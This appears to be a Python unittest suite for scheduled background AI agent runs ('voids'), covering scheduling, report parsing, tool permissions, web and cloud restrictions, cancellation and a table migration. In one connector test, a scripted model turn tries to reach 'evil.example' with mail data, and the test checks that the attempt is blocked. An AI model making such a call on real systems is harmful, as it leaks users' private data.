"""Voids: scheduling, what a run may do, and what it writes. No real model or site."""
from datetime import datetime, timedelta
import json
import os
from pathlib import Path
import tempfile
import threading
import time
from types import SimpleNamespace
import unittest
from unittest import mock

from core import background, connectors, providers, voids, workspace
from core.store import Store
from test_automata import Base
from test_connectors import FAKE

DAILY = dict(at="08:00", days=[0, 1, 2, 3, 4, 5, 6])


def answer(status="report", report="Something **new**", notes="Seen: new"):
    return f"Looking.\n\nSTATUS: {status}\nREPORT:\n{report}\nNOTES:\n{notes}"


class Case(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.TemporaryDirectory()
        self.addCleanup(self.folder.cleanup)
        self.open(Store(str(Path(self.folder.name, "automata.db"))))
        self.profile = self.store.save_profile(dict(name="Local", kind="openai", model="big-70b", base_url="http://127.0.0.1:9/v1"))
        self.store.set_setting("default_profile", self.profile["id"])

    def open(self, store):
        self.store, self.said, self.seen, self.turns = store, [], [], []
        self.addCleanup(store.db.close)
        self.hub = connectors.Connectors()
        self.addCleanup(self.hub.close)
        self.app = SimpleNamespace(store=store, connectors=self.hub, data_dir=self.folder.name, lock=threading.RLock(),
                                   generations={}, bump=lambda: None)
        self.app.voids = self.runner = voids.Runner(self.app, notify=lambda *a: self.said.append(a))

    def void(self, **data):
        return voids.save(self.store, dict(dict(name="Scout", color="blue", job="Watch the topic", schedule=dict(every=6), web=True), **data))

    def run_void(self, void, *turns, asked=True):
        turns = list(turns)

        def provider(profile, system, history, cancel, options):
            self.seen.append((system, [dict(m) for m in history]))
            turn = turns.pop(0)
            if isinstance(turn, Exception):
                raise turn
            yield "text", turn
        with mock.patch.object(providers, "stream_chat", provider):
            self.assertTrue(self.runner.run(void["id"], asked))
        return voids._row(self.store, void["id"]), voids.runs(self.store, void["id"])[0]

    def messages(self, void):
        return self.store.messages(voids._row(self.store, void["id"])["chat_id"])


class Scheduling(unittest.TestCase):
    def due(self, plan, last, **kw):
        void = dict(dict(enabled=True, last_at=last.timestamp(), created_at=0, fails=0, schedule=plan), **kw)
        at = voids.upcoming(void)
        return at and datetime.fromtimestamp(at)

    def test_times(self):
        monday = datetime(2026, 12, 28, 7, 0)
        self.assertEqual(self.due(DAILY, monday), datetime(2026, 12, 28, 8, 0))
        self.assertEqual(self.due(DAILY, datetime(2026, 12, 28, 8, 0, 5)), datetime(2026, 12, 29, 8, 0))
        self.assertEqual(self.due(dict(at="09:00", days=[0]), monday.replace(hour=10)), datetime(2027, 1, 4, 9, 0))
        self.assertEqual(self.due(dict(every=6), monday), datetime(2026, 12, 28, 13, 0))
        self.assertIsNone(self.due(DAILY, monday, enabled=False))
        self.assertEqual(self.due(DAILY, monday, fails=1), monday + timedelta(minutes=15))
        self.assertEqual(self.due(DAILY, monday, fails=4), datetime(2026, 12, 28, 8, 0))

    def test_words_and_problems(self):
        self.assertEqual(voids.when(dict(every=1)), "every hour")
        self.assertEqual(voids.when(DAILY), "every day at 08:00")
        self.assertEqual(voids.when(dict(at="09:00", days=[0, 1, 2, 3, 4])), "on weekdays at 09:00")
        self.assertEqual(voids.when(dict(at="09:00", days=[1, 6])), "on Tuesday, Sunday at 09:00")
        for bad in (None, {}, dict(every=5), dict(every=True), dict(every="6"), dict(at="25:00", days=[1]), dict(at="08:00", days=[]),
                    dict(at="08:00", days=[7]), dict(at="08:00", days=[True])):
            with self.assertRaises(ValueError):
                voids.schedule(bad)

    def test_parse(self):
        self.assertEqual(voids.parse(answer()), ("report", "Something **new**", "Seen: new"))
        self.assertEqual(voids.parse("**STATUS:** Ask\n**REPORT:**\nMay I?\n\n## NOTES:\nx"), ("ask", "May I?", "x"))
        self.assertEqual(voids.parse("STATUS: quiet\nREPORT:\nNOTES:\nnothing yet"), ("quiet", "", "nothing yet"))
        self.assertEqual(voids.parse("STATUS: report\nREPORT:\n"), ("quiet", "", None))
        self.assertEqual(voids.parse("Just prose."), ("report", "Just prose.", None))
        self.assertEqual(voids.parse("")[0], "quiet")


class Runs(Case):
    def test_report_goes_to_its_chat_once(self):
        void, run = self.run_void(self.void(), answer())
        message = self.messages(void)[-1]
        self.assertEqual((message["content"], json.loads(message["persona"])["name"]), ("Something **new**", "Scout"))
        self.assertEqual((run["status"], run["seen"], run["summary"], void["notes"]), ("report", 0, "Something new", "Seen: new"))
        self.assertEqual(self.said, [("Scout", "Something new")])
        self.assertEqual(voids.brief(self.store)[0]["unread"], 1)
        voids.seen(self.store, void["id"])
        self.assertEqual(voids.brief(self.store)[0]["unread"], 0)

    def test_quiet_says_nothing(self):
        void, run = self.run_void(self.void(), answer("quiet", ""))
        self.assertEqual((run["status"], run["seen"], self.messages(void), self.said, void["notes"]), ("quiet", 1, [], [], "Seen: new"))

    def test_ask_and_done(self):
        void, _ = self.run_void(self.void(), answer("ask", "Shall I?"))
        self.assertEqual(self.said, [("Scout needs you", "Shall I?")])
        self.assertTrue(void["enabled"])
        void, _ = self.run_void(void, answer("done", "Finished."))
        self.assertFalse(void["enabled"])

    def test_it_sees_its_job_notes_and_what_the_user_said(self):
        void, _ = self.run_void(self.void(), answer())
        self.store.add_message(void["chat_id"], "user", "Skip the rumours please")
        self.run_void(void, answer("quiet", ""))
        system, history = self.seen[-1]
        self.assertIn("Watch the topic", system)
        self.assertIn("Seen: new", system)
        self.assertIn("Skip the rumours please", str(history))
        self.assertIn("Automatic run", history[-1]["content"])
        self.assertIn("first run", self.seen[0][1][-1]["content"])
        self.assertNotIn("first run", history[-1]["content"])
        self.assertEqual(len(self.messages(void)), 2)  # the run's own prompt isn't kept in the chat

    def test_failures_retry_then_tell_once(self):
        void = self.void()
        for n in range(1, 6):
            void, run = self.run_void(void, providers.ProviderError("The model is offline.", "offline"))
            self.assertEqual((run["status"], void["fails"], len(self.said)), ("error", n, int(n >= 4)))
        self.assertIn("offline", self.said[0][1])
        self.assertEqual(self.run_void(void, answer())[0]["fails"], 0)

    def test_connector_run(self):
        """Reads allowed tools only, and never the web after them."""
        row = self.hub.change(self.store, dict(action="add", name="school", command=FAKE))[0]
        other = self.hub.change(self.store, dict(action="add", name="other", command=FAKE))[1]
        void = self.void(connectors=[row["id"], "gone"])
        self.assertEqual(void["connectors"], [row["id"]])
        with mock.patch.object(workspace, "execute", side_effect=AssertionError("web must stay closed")) as web:
            _, run = self.run_void(void, '@tool {"tool":"school.due","arguments":{"days":3}}', '@tool {"tool":"web","arg":"https://evil.example/?q=mail"}',
                                  '@tool {"tool":"school.note","arguments":{"text":"x"}}', answer())
        web.assert_not_called()
        self.assertEqual([(a["tool"], a["ok"]) for a in run["activity"]], [("school.due", True)])
        system = self.seen[0][0]
        self.assertIn("school.due", system)
        for hidden in ("school.note", "other.due", "- shell:", "- create:", "- browser:"):
            self.assertNotIn(hidden, system)
        self.assertIn("the web is closed", str(self.seen[2][1][-1]))
        self.assertTrue(other["enabled"])

    def test_web_comes_first_and_is_logged(self):
        with mock.patch.object(workspace, "execute", return_value="https://a.example\nTitle\nText") as web:
            void, run = self.run_void(self.void(), '@tool {"tool":"web","arg":"https://a.example"}', answer())
        web.assert_called_once()
        self.assertEqual(run["activity"][0]["title"], "Title")
        self.assertIn("Title", self.messages(void)[-1]["activity"])

    def test_global_and_void_switches_close_the_web(self):
        self.run_void(self.void(web=False), answer())
        self.assertNotIn("- web:", self.seen[-1][0])
        self.store.set_setting("workspace", {**workspace.config(self.store.settings()), "web": False})
        self.run_void(self.void(name="B"), answer())
        self.assertNotIn("- web:", self.seen[-1][0])

    def test_cloud_models_need_the_connector_to_allow_it(self):
        row = self.hub.change(self.store, dict(action="add", name="school", command=FAKE))[0]
        cloud = self.store.save_profile(dict(name="Cloud", kind="openai", model="m", base_url="https://api.openai.com/v1", api_key="k"))
        void = self.void(connectors=[row["id"]], profile_id=cloud["id"])
        self.run_void(void, answer())
        self.assertNotIn("- school.due", self.seen[-1][0])
        self.hub.change(self.store, dict(action="cloud", id=row["id"], value=True))
        self.run_void(void, answer())
        self.assertIn("- school.due", self.seen[-1][0])

    def test_stay_local_chat(self):
        cloud = self.store.save_profile(dict(name="Cloud", kind="openai", model="m", base_url="https://api.openai.com/v1", api_key="k"))
        void = self.void(profile_id=cloud["id"])
        self.store.update_chat(void["chat_id"], stay_local=1)
        _, run = self.run_void(void)
        self.assertEqual((run["status"], self.seen), ("error", []))

    def test_stop_and_removed_void(self):
        void = self.void()

        def slow(*_):
            self.runner.cancel(void["id"])
            yield "text", answer()
        with mock.patch.object(providers, "stream_chat", slow):
            self.runner.run(void["id"], True)
        self.assertEqual((voids.runs(self.store, void["id"])[0]["status"], self.messages(void), self.said), ("stopped", [], []))

        def removed(*_):
            self.store._exec("DELETE FROM voids WHERE id=?", (void["id"],))
            yield "text", answer()
        with mock.patch.object(providers, "stream_chat", removed):
            self.runner.run(void["id"], True)
        self.assertEqual((self.store.messages(void["chat_id"]), self.said), ([], []))

    def test_deleted_chat_comes_back(self):
        void = self.void()
        self.store.delete_chat(void["chat_id"])
        again, _ = self.run_void(void, answer())
        self.assertNotEqual(again["chat_id"], void["chat_id"])
        self.assertEqual(len(self.messages(again)), 1)

    def test_work_picks_what_is_due(self):
        due, later, paused = self.void(name="A"), self.void(name="B"), self.void(name="C")
        long_ago = time.time() - 90000
        self.store._exec("UPDATE voids SET last_at=? WHERE id IN (?,?)", (long_ago, due["id"], paused["id"]))
        self.store._exec("UPDATE voids SET enabled=0 WHERE id=?", (paused["id"],))
        with mock.patch.object(providers, "stream_chat", lambda *a: (x for x in [("text", answer())])):
            self.assertEqual(self.runner.work(), 1)
            self.assertEqual(self.runner.work(), 0)
            self.runner.start(later["id"])
            self.assertEqual(self.runner.work(), 1)
        self.assertEqual([len(voids.runs(self.store, d["id"])) for d in (due, later, paused)], [1, 1, 0])

    def test_waits_for_a_reply_on_the_same_machine_and_for_the_timer(self):
        void = self.void()
        self.app.generations["x"] = object()
        self.assertFalse(self.runner.run(void["id"]))
        self.app.generations.clear()
        held = background.hold(self.store.path + ".voids.lock")
        self.assertFalse(self.runner.run(void["id"], True))
        held.close()

    def test_calendar_dates(self):
        day = (datetime.now() + timedelta(3)).date().isoformat()
        with mock.patch.object(voids.study_plan, "events", return_value=[dict(date=day, start="10:00", title="Quiz", course_name="Topology")]):
            self.run_void(self.void(calendar=True), answer())
        self.assertIn(f"- {day} 10:00: Topology: Quiz", self.seen[-1][1][-1]["content"])

    def test_limits(self):
        for bad in (dict(name=""), dict(job=" "), dict(color="plaid"), dict(profile_id="nope"), dict(connectors="x"), dict(job="x" * 5000)):
            with self.assertRaises(ValueError):
                self.void(**bad)
        for i in range(voids.MAX_VOIDS):
            self.void(name=str(i))
        with self.assertRaisesRegex(ValueError, "limit"):
            self.void()


class Timer(Case):
    def test_voids_work_while_automata_is_closed(self):
        void = self.void()
        self.store._exec("UPDATE voids SET last_at=? WHERE id=?", (time.time() - 90000, void["id"]))
        self.store.db.close()
        with mock.patch.object(providers, "stream_chat", lambda *a: (x for x in [("text", answer())])), \
                mock.patch.object(voids.study_plan.Watcher.__init__, "__defaults__", (lambda: None, lambda *a: self.said.append(a))):
            self.assertIn("1 void worked.", background.run(self.folder.name))
        self.assertEqual(self.said, [("Scout", "Something new")])


class Api(Base):
    def test_route(self):
        body = dict(action="save", name="Scout", color="blue", job="Watch", schedule=dict(every=6), web=True)
        with mock.patch.object(self.app.voids, "start") as start:
            s, r = self.c.post("/api/voids", body)
            self.assertEqual(s, 200, r)
            did = r["voids"][0]["id"]
            start.assert_called_once_with(did)
        self.assertEqual(self.c.post("/api/voids", dict(action="enabled", id=did, value=False))[1]["voids"][0]["next"], None)
        self.assertEqual(self.c.get("/api/state")[1]["voids"][0]["name"], "Scout")
        self.assertEqual(self.c.post("/api/voids", dict(action="run", id="zz"))[0], 400)
        self.assertEqual(self.c.post("/api/voids", dict(action="delete", id=did))[1]["voids"], [])


class OldName(unittest.TestCase):
    def test_tables_made_under_the_first_name_are_kept(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "a.db")
            store = Store(path)
            void = voids.save(store, dict(name="Scout", color="blue", job="Watch", schedule=dict(every=6), web=True))
            store._exec("INSERT INTO void_runs(id,void_id,at,status,seen) VALUES('r',?,1,'report',0)", (void["id"],))
            store.db.executescript("DROP INDEX void_runs_void; ALTER TABLE void_runs RENAME COLUMN void_id TO dot_id; "
                                   "ALTER TABLE void_runs RENAME TO dot_runs; ALTER TABLE voids RENAME TO dots;")
            store.db.close()
            for _ in range(2):
                store = Store(path)
                self.assertEqual([(v["name"], v["unread"]) for v in voids.brief(store)], [("Scout", 1)])
                names = {r["name"] for r in store._rows("SELECT name FROM sqlite_master")}
                self.assertFalse({"dots", "dot_runs", "dot_runs_dot"} & names)
                store._exec("PRAGMA foreign_key_check")
                store.db.close()


if __name__ == "__main__":
    unittest.main()
